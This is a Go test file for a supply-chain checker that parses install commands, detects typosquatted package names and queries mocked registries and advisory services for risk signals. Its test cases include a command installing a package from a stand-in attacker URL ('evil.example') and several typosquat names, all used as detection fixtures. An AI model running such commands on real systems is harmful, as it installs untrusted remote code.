package supply

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/agentv-dev/agentv-shield/rules/cmdparse"
)

func TestParseInstallCommands(t *testing.T) {
	cases := []struct {
		line, shell string
		want        []string // eco:name@version (source)
	}{
		{"npm install express lodash@4.17.21 -D", "bash", []string{"npm:express@ (registry)", "npm:lodash@4.17.21 (registry)"}},
		{"npm i @types/node@^20 --save-dev", "bash", []string{"npm:@types/node@ (registry)"}},
		{"pnpm add react@18.2.0", "bash", []string{"npm:react@18.2.0 (registry)"}},
		{"npx -y create-vite@5.1.0 app", "bash", []string{"npm:create-vite@5.1.0 (registry)"}},
		{"yarn dlx cowsay hi", "bash", []string{"npm:cowsay@ (registry)"}},
		{"npm install", "bash", nil},
		{"npm run build", "bash", nil},
		{"pip install requests==2.31.0 'flask[async]>=2' -r req.txt", "bash", []string{"PyPI:requests@2.31.0 (registry)", "PyPI:flask@ (registry)"}},
		{"python -m pip install --upgrade pip", "bash", []string{"PyPI:pip@ (registry)"}},
		{"pip3 install git+https://github.com/x/y.git", "bash", []string{"PyPI:git+https://github.com/x/y.git@ (git)"}},
		{"uv add httpx", "bash", []string{"PyPI:httpx@ (registry)"}},
		{"uv pip install -e .", "bash", nil},
		{"uvx ruff check", "bash", []string{"PyPI:ruff@ (registry)"}},
		{"poetry add pendulum@3.0.0", "bash", []string{"PyPI:pendulum@3.0.0 (registry)"}},
		{"cargo add serde@1.0.200 --features derive", "bash", []string{"crates.io:serde@1.0.200 (registry)"}},
		{"cargo install ripgrep", "bash", []string{"crates.io:ripgrep@ (registry)"}},
		{"go get github.com/spf13/cobra@v1.8.0", "bash", []string{"Go:github.com/spf13/cobra@1.8.0 (registry)"}},
		{"go install ./cmd/...", "bash", nil},
		{"sudo gem install rails -v 7.1.3", "bash", []string{"RubyGems:rails@7.1.3 (registry)"}},
		{"composer require monolog/monolog:3.5.0", "bash", []string{"Packagist:monolog/monolog@3.5.0 (registry)"}},
		{"brew install jq", "bash", []string{"Homebrew:jq@ (registry)"}},
		{"cd web && npm i ./local-pkg.tgz", "bash", []string{"npm:./local-pkg.tgz@ (path)"}},
		{"npm install https://evil.example/p.tgz", "bash", []string{"npm:https://evil.example/p.tgz@ (url)"}},
		{"npm install express; pip install requests", "powershell", []string{"npm:express@ (registry)", "PyPI:requests@ (registry)"}},
	}
	for _, c := range cases {
		var got []string
		for _, s := range Parse(cmdparse.Parse(c.line, c.shell)) {
			got = append(got, fmt.Sprintf("%s:%s@%s (%s)", s.Ecosystem, s.Name, s.Version, s.Source))
		}
		if fmt.Sprint(got) != fmt.Sprint(c.want) {
			t.Errorf("%q\n got %v\nwant %v", c.line, got, c.want)
		}
	}
}

func TestTyposquat(t *testing.T) {
	tp := []struct{ eco, name, of string }{
		{Npm, "expresss", "express"}, {Npm, "lodahs", "lodash"}, {Npm, "reqeust", "request"}, {Npm, "axois", "axios"},
		{Npm, "lodash-js", "lodash"}, {PyPI, "reqests", "requests"}, {PyPI, "python-dateutils", "python-dateutil"},
		{PyPI, "beautifulsoup", "beautifulsoup4"}, {PyPI, "requests-py", "requests"}, {Crates, "serde_jsno", "serde_json"},
		{PyPI, "colorma", "colorama"},
	}
	for _, c := range tp {
		if of, _ := Typosquat(c.eco, c.name); of != c.of {
			t.Errorf("%s %q: got %q, want %q", c.eco, c.name, of, c.of)
		}
	}
	fp := []struct{ eco, name string }{
		{Npm, "express"}, {Npm, "react-dom"}, {Npm, "preact"}, {Npm, "vitest"}, {Npm, "mocha"}, {Npm, "my-company-utils"},
		{Npm, "zx"}, {Npm, "ky"}, {Npm, "pnpm"}, {PyPI, "Requests"}, {PyPI, "python_dateutil"}, {PyPI, "flask-cors"},
		{PyPI, "pytest-mock"}, {PyPI, "numpy"}, {PyPI, "httpie"}, {Crates, "serde"}, {Crates, "tokio-util"}, {Npm, "react-dnd"},
		{RubyGems, "rails"}, {Npm, "ws"}, {Npm, "pg"},
	}
	for _, c := range fp {
		if of, _ := Typosquat(c.eco, c.name); of != "" {
			t.Errorf("%s %q flagged as typosquat of %q", c.eco, c.name, of)
		}
	}
}

// fakeRegistries serves canned answers for the npm, PyPI and OSV APIs.
func fakeRegistries(t *testing.T, hits *atomic.Int64) Endpoints {
	created := time.Now().Add(-3 * 24 * time.Hour).UTC().Format(time.RFC3339)
	old := time.Now().Add(-3000 * 24 * time.Hour).UTC().Format(time.RFC3339)
	mux := http.NewServeMux()
	mux.HandleFunc("/npm/", func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		name := strings.TrimPrefix(r.URL.EscapedPath(), "/npm/")
		switch name {
		case "express":
			fmt.Fprintf(w, `{"dist-tags":{"latest":"4.0.0"},"versions":{"4.0.0":{}},"time":{"created":%q,"4.0.0":%q}}`, old, old)
		case "fresh-thing":
			fmt.Fprintf(w, `{"dist-tags":{"latest":"0.0.1"},"versions":{"0.0.1":{"hasInstallScript":true}},"time":{"created":%q,"0.0.1":%q}}`, created, created)
		default:
			http.NotFound(w, r)
		}
	})
	mux.HandleFunc("/dl/", func(w http.ResponseWriter, r *http.Request) {
		if strings.HasSuffix(r.URL.Path, "express") {
			fmt.Fprint(w, `{"downloads":30000000}`)
			return
		}
		fmt.Fprint(w, `{"downloads":12}`)
	})
	mux.HandleFunc("/pypi/", func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		if strings.HasPrefix(r.URL.Path, "/pypi/reqests/") {
			fmt.Fprintf(w, `{"info":{"version":"1.0"},"releases":{"1.0":[{"packagetype":"sdist","upload_time_iso_8601":%q}]}}`, created)
			return
		}
		http.NotFound(w, r)
	})
	mux.HandleFunc("/osv", func(w http.ResponseWriter, r *http.Request) {
		var q struct {
			Package struct{ Name string } `json:"package"`
		}
		_ = json.NewDecoder(r.Body).Decode(&q)
		if q.Package.Name == "reqests" {
			fmt.Fprint(w, `{"vulns":[{"id":"MAL-2024-1234"},{"id":"GHSA-xxxx","aliases":[]}]}`)
			return
		}
		fmt.Fprint(w, `{}`)
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return Endpoints{Npm: srv.URL + "/npm", NpmDownloads: srv.URL + "/dl", PyPI: srv.URL + "/pypi", OSV: srv.URL + "/osv"}
}

func TestCheckerLookupsAndCache(t *testing.T) {
	var hits atomic.Int64
	c := New(fakeRegistries(t, &hits), "", true)
	cmds := cmdparse.Parse("npm i express fresh-thing totally-made-up-pkg && pip install reqests", "bash")
	reports, done := c.Check(cmds, "", 0)
	if done == nil || len(reports) != 4 || reports[0]["status"] != "pending" {
		t.Fatalf("first check should be pending: %v %v", done, reports)
	}
	if of := reports[3]["typosquat_of"]; of != "requests" {
		t.Fatalf("offline typosquat missing while pending: %v", reports[3])
	}
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Fatal("lookups did not finish")
	}
	reports, done = c.Check(cmds, "", 0)
	if done != nil {
		t.Fatal("second check should be cached")
	}
	byName := map[string]map[string]any{}
	for _, r := range reports {
		byName[r["name"].(string)] = r
		if r["status"] != "checked" {
			t.Fatalf("not checked: %v", r)
		}
	}
	if byName["express"]["exists"] != true || byName["express"]["weekly_downloads"].(int64) != 30000000 || byName["express"]["age_days"].(float64) < 2000 {
		t.Fatalf("express: %v", byName["express"])
	}
	f := byName["fresh-thing"]
	if f["install_scripts"] != true || f["age_days"].(float64) > 4 || f["weekly_downloads"].(int64) != 12 {
		t.Fatalf("fresh-thing: %v", f)
	}
	if byName["totally-made-up-pkg"]["exists"] != false {
		t.Fatalf("missing package: %v", byName["totally-made-up-pkg"])
	}
	r := byName["reqests"]
	if fmt.Sprint(r["malicious"]) != "[MAL-2024-1234]" || fmt.Sprint(r["vulns"]) != "[]" || r["install_scripts"] != true {
		t.Fatalf("reqests: %v", r)
	}
	before := hits.Load()
	c.Check(cmds, "", 0)
	if hits.Load() != before {
		t.Fatal("cache not used")
	}
}

func TestCheckerOffline(t *testing.T) {
	c := New(Endpoints{Npm: "http://127.0.0.1:1"}, "", false)
	reports, done := c.Check(cmdparse.Parse("npm i expresss", "bash"), "", time.Second)
	if done != nil || reports[0]["status"] != "offline" || reports[0]["typosquat_of"] != "express" {
		t.Fatalf("%v %v", done, reports)
	}
}

func TestCheckerWaitAndFailure(t *testing.T) {
	c := New(Endpoints{Npm: "http://127.0.0.1:1", NpmDownloads: "http://127.0.0.1:1"}, "", true)
	reports, done := c.Check(cmdparse.Parse("npm i something", "bash"), "", 3*time.Second)
	if done != nil || reports[0]["status"] != "lookup_failed" {
		t.Fatalf("unreachable registry: %v %v", done, reports)
	}
}

func BenchmarkCheckCached(b *testing.B) {
	var hits atomic.Int64
	c := New(fakeRegistries(&testing.T{}, &hits), "", true)
	cmds := cmdparse.Parse("npm i express", "bash")
	_, done := c.Check(cmds, "", 0)
	<-done
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		c.Check(cmds, "", 0)
	}
}

// A failed look-up of malicious packages must not count as a clean result.
func TestFailedAdvisoriesAreRetried(t *testing.T) {
	var hits atomic.Int64
	ep := fakeRegistries(t, &hits)
	ep.OSV = "http://127.0.0.1:1"
	c := New(ep, "", true)
	reports, _ := c.Check(cmdparse.Parse("pip install reqests", "bash"), "", 5*time.Second)
	if reports[0]["note"] == nil {
		t.Fatalf("the report does not say it: %v", reports[0])
	}
	for _, e := range c.cache {
		e.At = time.Now().Add(-ttlFailed - time.Minute)
		if e.fresh() {
			t.Error("kept as checked although the look-up failed")
		}
	}
}
